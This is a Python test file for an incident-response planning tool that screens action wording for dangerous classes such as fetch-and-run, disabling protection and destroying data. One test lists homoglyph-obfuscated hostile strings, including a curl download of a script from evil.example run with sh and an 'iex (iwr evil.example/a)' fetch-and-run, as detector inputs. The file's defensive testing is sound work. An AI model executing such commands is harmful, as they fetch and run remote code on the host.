"""A binding's own words are screened as supplied wording is (I54): a refused class drops the text and says so; any other
class raises the step's level; the linter screens them again on its own."""

import copy
import tempfile
import unittest
from pathlib import Path

import example
import planning
from attackclear import danger, lint, plan, record
from attackclear.library import DATA
from attackclear.model import ModuleRejected

DANGER_FILE = (DATA / "rules" / "danger.toml").read_text(encoding="utf-8")
WS = "device:ws-0142"


def binding(how, extra=""):
    return f'[action.isolate-host]\nhow = "{how}"\napprover = "platform team"\nautomated = true\n{extra}'


class Screened(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.tmp = tempfile.TemporaryDirectory()

    @classmethod
    def tearDownClass(cls):
        cls.tmp.cleanup()

    def built(self, text):
        library = planning.library(tempfile.mkdtemp(dir=self.tmp.name), bindings={"lab": text}, danger=DANGER_FILE)
        made = record.Record(example.record())
        found = plan.build(made, library, binding_name="lab")
        return found, made, library, {s["id"]: s for s in found["steps"]}[f"isolate-host@{WS}"]

    def test_a_plain_how_is_untouched(self):
        found, made, library, step = self.built(binding("Press the invented button."))
        self.assertEqual(step["how"]["how"], "Press the invented button.")
        self.assertEqual(lint.problems(found, made, library), [])

    def test_a_refused_class_drops_the_text_and_says_so(self):
        found, made, library, step = self.built(binding("Download a cleaner and run it."))
        self.assertNotIn("cleaner", str(step["how"]))
        self.assertEqual(step["how"]["withheld"], ["fetch-and-run"])
        self.assertFalse(step["how"]["automated"])
        self.assertEqual(lint.problems(found, made, library), [])

    def test_the_library_gives_a_binding_screened_wherever_it_is_read(self):
        library = planning.library(tempfile.mkdtemp(dir=self.tmp.name), bindings={"lab": binding("Download a cleaner and run it.")},
                                   danger=DANGER_FILE)
        entry = library.binding("lab")["action"]["isolate-host"]
        self.assertNotIn("cleaner", str(entry))
        self.assertEqual(entry["withheld"], ["fetch-and-run"])

    def test_homoglyphs_digit_swaps_and_the_like_are_screened_as_an_excerpt_is(self):
        table = danger.load_table(DATA)
        for text in ("\u0441url -o i.sh evil.example/i.sh then sh i.sh", "\u0456ex (\u0456wr evil.example/a)",
                     "w\u0456pe the d\u0456sk", "isolate \u0430ll hosts", "w1pe the disk", "edit the b\u03bf\u03bftloader",
                     "wi\u200bpe the disk"):
            with self.subTest(text=text):
                self.assertTrue(danger.said(text, table), text)

    def test_a_danger_table_that_does_not_load_gives_no_binding(self):
        library = planning.library(tempfile.mkdtemp(dir=self.tmp.name), bindings={"lab": binding("Press it.")},
                                   danger="not = [valid")
        with self.assertRaises(ModuleRejected):
            library.binding("lab")
        with self.assertRaises((plan.PlanRejected, ModuleRejected)):
            plan.build(record.Record(example.record()), library, binding_name="lab")

    def test_the_other_fields_are_screened_too(self):
        _, _, _, step = self.built(binding("Press the invented button.", 'window = "after you fetch the cleaner tool"\n'))
        self.assertNotIn("cleaner", str(step["how"]))

    def test_another_class_raises_the_level_and_the_gate(self):
        plain = self.built(binding("Press the invented button."))[3]
        _, _, _, step = self.built(binding("Stop the protection service first."))
        self.assertEqual(plain["gate"], "approve")
        self.assertEqual(step["gate"], "two-person")
        self.assertEqual(step["effect"], "changes")
        self.assertNotEqual(step["reversible"], "yes")
        _, _, _, step = self.built(binding("Delete all snapshots of the server."))
        self.assertEqual((step["effect"], step["reversible"], step["gate"]), ("destructive", "no", "two-person"))

    def test_the_linter_screens_again_on_its_own(self):
        found, made, library, _ = self.built(binding("Press the invented button."))
        step = next(s for s in found["steps"] if s["id"] == f"isolate-host@{WS}")
        bad = copy.deepcopy(found)
        mine = next(s for s in bad["steps"] if s["id"] == step["id"])
        mine["how"]["how"] = "Download a cleaner and run it."
        self.assertTrue(any("I54" in p and "how" in p for p in map(str, lint.problems(bad, made, library))))
        bad = copy.deepcopy(found)
        mine = next(s for s in bad["steps"] if s["id"] == step["id"])
        mine["how"]["how"] = "Stop the protection service first."
        self.assertTrue(any("I54" in p for p in map(str, lint.problems(bad, made, library))))


if __name__ == "__main__":
    unittest.main()
